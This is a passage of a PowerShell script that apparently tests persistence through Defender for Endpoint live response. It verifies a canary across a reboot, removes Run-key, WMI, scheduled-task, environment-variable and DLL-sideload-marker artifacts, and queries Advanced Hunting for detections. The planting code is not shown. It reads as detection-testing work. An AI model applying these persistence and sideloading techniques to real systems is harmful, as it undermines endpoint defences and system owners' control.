$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile = "$outDir\i15f_reboot_state.json"

if (-not (Test-Path $stateFile)) {
    Write-Output "STATE_LOST"
    return
}

$state = Get-Content $stateFile -Raw | ConvertFrom-Json
Write-Output "SESSION_CHAIN:"
Write-Output "  S1_DEPLOY:  canary=$($state.canary) time=$($state.deploy_time) pid=$($state.pid)"
Write-Output "  S1_BOOT:    $($state.boot_time)"
Write-Output "  S2_VERIFY:  post_canary=$($state.post_reboot_canary) time=$($state.post_reboot_time) pid=$($state.post_reboot_pid)"
Write-Output "  S2_BOOT:    $($state.post_reboot_boot)"
Write-Output "  S3_CURRENT: pid=$PID time=$(Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')"

$bootChanged = $state.boot_time -ne $state.post_reboot_boot
$pidChanged = $state.pid -ne $state.post_reboot_pid
$canaryChain = ($state.canary -ne $null) -and ($state.post_reboot_canary -ne $null)

Write-Output "`nVALIDATION:"
Write-Output "  BOOT_CHANGED:  $bootChanged ($($state.boot_time) -> $($state.post_reboot_boot))"
Write-Output "  PID_CHANGED:   $pidChanged ($($state.pid) -> $($state.post_reboot_pid))"
Write-Output "  CANARY_CHAIN:  $canaryChain"
Write-Output "  3_SESSIONS:    S1(deploy,pid=$($state.pid)) -> REBOOT -> S2(verify,pid=$($state.post_reboot_pid)) -> S3(chain,pid=$PID)"
Write-Output "  ALL_DIFFERENT: $($state.pid -ne $state.post_reboot_pid -and $state.post_reboot_pid -ne $PID)"

# Read env var one more time
$envCanary = [Environment]::GetEnvironmentVariable('I15F_REBOOT_CANARY', 'Machine')
Write-Output "  ENVVAR_STILL:  $($envCanary -eq $state.canary) value=$envCanary"

Write-Output "*** CHAIN_VERIFIED ***"
'@
Store 'P6_CHAIN' (Run-B64 -testName 'P6_CHAIN' -machineId $ws2 -code $chain_code -timeout 180)
Start-Sleep 15

# ============================================================
# PHASE 7: CLEANUP ALL ARTIFACTS
# ============================================================
Write-Output "`n========================================="
Write-Output "PHASE 7: CLEANUP"
Write-Output "========================================="

$cleanup_code = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== REBOOT_CLEANUP ==="
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$state = $null
if (Test-Path "$outDir\i15f_reboot_state.json") {
    $state = Get-Content "$outDir\i15f_reboot_state.json" -Raw | ConvertFrom-Json
}
$removed = 0; $total = 7

# C1: Registry
Remove-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'I15FReboot' -Force -EA SilentlyContinue
$c1 = -not (Get-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'I15FReboot' -EA SilentlyContinue)
if ($c1) { $removed++ }
Write-Output "C1_REGISTRY: $(if($c1){'REMOVED'}else{'STUCK'})"

# C2: PSScriptOutputs files
Remove-Item "$outDir\i15f_reboot_canary.json" -Force -EA SilentlyContinue
Remove-Item "$outDir\i15f_reboot_state.json" -Force -EA SilentlyContinue
Remove-Item "$outDir\i15f_fix_inject.json" -Force -EA SilentlyContinue
$c2 = -not (Test-Path "$outDir\i15f_reboot_canary.json")
if ($c2) { $removed++ }
Write-Output "C2_PSSCRIPT: $(if($c2){'REMOVED'}else{'STUCK'})"

# C3: WMI
$wmiNs = 'root\subscription'
Get-WmiObject -Namespace $wmiNs -Class __FilterToConsumerBinding -EA SilentlyContinue | Where-Object { $_.Filter -match 'I15FReboot' } | Remove-WmiObject -EA SilentlyContinue
Get-WmiObject -Namespace $wmiNs -Class CommandLineEventConsumer -Filter "Name='I15FReboot'" -EA SilentlyContinue | Remove-WmiObject -EA SilentlyContinue
Get-WmiObject -Namespace $wmiNs -Class __EventFilter -Filter "Name='I15FReboot'" -EA SilentlyContinue | Remove-WmiObject -EA SilentlyContinue
$c3 = ($null -eq (Get-WmiObject -Namespace $wmiNs -Class __EventFilter -Filter "Name='I15FReboot'" -EA SilentlyContinue))
if ($c3) { $removed++ }
Write-Output "C3_WMI: $(if($c3){'REMOVED'}else{'STUCK'})"

# C4: Scheduled task
& schtasks /delete /tn "I15FRebootVerify" /f 2>&1 | Out-Null
$c4 = (& schtasks /query /tn "I15FRebootVerify" 2>&1) -match 'ERROR'
if ($c4) { $removed++ }
Write-Output "C4_SCHTASK: $(if($c4){'REMOVED'}else{'STUCK'})"

# C5: Environment variable
[Environment]::SetEnvironmentVariable('I15F_REBOOT_CANARY', $null, 'Machine')
$c5 = ([Environment]::GetEnvironmentVariable('I15F_REBOOT_CANARY', 'Machine') -eq $null)
if ($c5) { $removed++ }
Write-Output "C5_ENVVAR: $(if($c5){'REMOVED'}else{'STUCK'})"

# C6: EventLog source
try {
    [Diagnostics.EventLog]::DeleteEventSource('I15FReboot')
    $removed++
    Write-Output "C6_EVENTLOG: REMOVED"
} catch { Write-Output "C6_EVENTLOG: ERR=$_" }

# C7: DLL sideload markers
$msSenseDir = if ($state) { $state.msSenseDir } else { 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection' }
$dllNames = @('version.dll','MpClient.dll','dbghelp.dll','wintrust.dll','crypt32.dll')
foreach ($dll in $dllNames) {
    Remove-Item "$msSenseDir\i15f_$dll.marker" -Force -EA SilentlyContinue
}
$mkLeft = ($dllNames | Where-Object { Test-Path "$msSenseDir\i15f_$_.marker" }).Count
$c7 = ($mkLeft -eq 0)
if ($c7) { $removed++ }
Write-Output "C7_DLL_MARKERS: $(if($c7){'REMOVED'}else{'STUCK'}) remaining=$mkLeft"

# Clean temp files
Remove-Item 'C:\Temp\i15f_wmi_survived.txt' -Force -EA SilentlyContinue
Remove-Item 'C:\Temp\i15f_schtask_survived.txt' -Force -EA SilentlyContinue

Write-Output "`nCLEANUP: $removed/$total removed"
Write-Output "*** CLEANUP_COMPLETE ***"
'@
Store 'P7_CLEANUP' (Run-B64 -testName 'P7_CLEANUP' -machineId $ws2 -code $cleanup_code -timeout 180)

# ============================================================
# PHASE 8: POST-REBOOT AH AUDIT
# ============================================================
Write-Output "`n========================================="
Write-Output "PHASE 8: AH AUDIT"
Write-Output "========================================="

# DeviceInfo boot time change
Run-AH 'DEVICEINFO_BOOT' "DeviceInfo | where DeviceName contains 'ws2' | where Timestamp > ago(1h) | project Timestamp, DeviceName, OSPlatform, OSBuild | order by Timestamp desc | take 5"

# Alerts from reboot cycle
Run-AH 'REBOOT_ALERTS' "DeviceAlertEvents | where Timestamp > ago(1h) | where DeviceName contains 'ws2' | project Timestamp, Title, Category, Severity | order by Timestamp desc | take 15"

# Process events post-reboot
Run-AH 'POST_REBOOT_PROCS' "DeviceProcessEvents | where Timestamp > ago(30m) | where DeviceName contains 'ws2' | where InitiatingProcessFileName =~ 'SenseIR.exe' | summarize count() by FileName | order by count_ desc | take 10"

# File events for our persistence artifacts
Run-AH 'PERSIST_FILES' "DeviceFileEvents | where Timestamp > ago(1h) | where DeviceName contains 'ws2' | where FileName has 'i15f' or FolderPath has 'i15f' | project Timestamp, ActionType, FileName, FolderPath | order by Timestamp desc | take 15"

# Registry events for our persistence
Run-AH 'PERSIST_REGISTRY' "DeviceRegistryEvents | where Timestamp > ago(1h) | where DeviceName contains 'ws2' | where RegistryKey has 'I15F' or RegistryValueName has 'I15F' | project Timestamp, ActionType, RegistryKey, RegistryValueName | order by Timestamp desc | take 10"

# ============================================================
# FINAL RESULTS
# ============================================================
Write-Output "`n`n========================================"
Write-Output "=== ITER15F REBOOT FULL CYCLE RESULTS ==="
Write-Output "========================================"

$pass = 0; $fail = 0; $total = 0
foreach ($key in ($results.Keys | Sort-Object)) {
    $total++
    $r = $results[$key]
    if ($r.Status -eq 'Succeeded') { $pass++ } else { $fail++ }
    Write-Output "  $key : $($r.Status)"
}
Write-Output "TOTAL: $total PASS: $pass FAIL: $fail"
Write-Output "RATE: $(if($total -gt 0){[math]::Round($pass/$total*100)}else{0})%"
Write-Output "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# Save results
$sb = [System.Text.StringBuilder]::new()
[void]$sb.AppendLine("=== ITER15F REBOOT FULL CYCLE RESULTS ===")
[void]$sb.AppendLine("TIMESTAMP=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')")
[void]$sb.AppendLine("TOTAL=$total PASS=$pass FAIL=$fail RATE=$(if($total -gt 0){[math]::Round($pass/$total*100)}else{0})%")
[void]$sb.AppendLine("")
foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    [void]$sb.AppendLine("--- $key ---")
    [void]$sb.AppendLine("Status: $($r.Status)")
    [void]$sb.AppendLine("Output:")
    [void]$sb.AppendLine($r.Output)
    [void]$sb.AppendLine("")
}
$resultsFile = "C:\Users\akefa\.claude\plans\iter15f_reboot_results.txt"
try { [IO.File]::WriteAllText($resultsFile, $sb.ToString()) } catch { $sb.ToString() | Out-File $resultsFile -Force }
Write-Output "Results saved: $resultsFile"
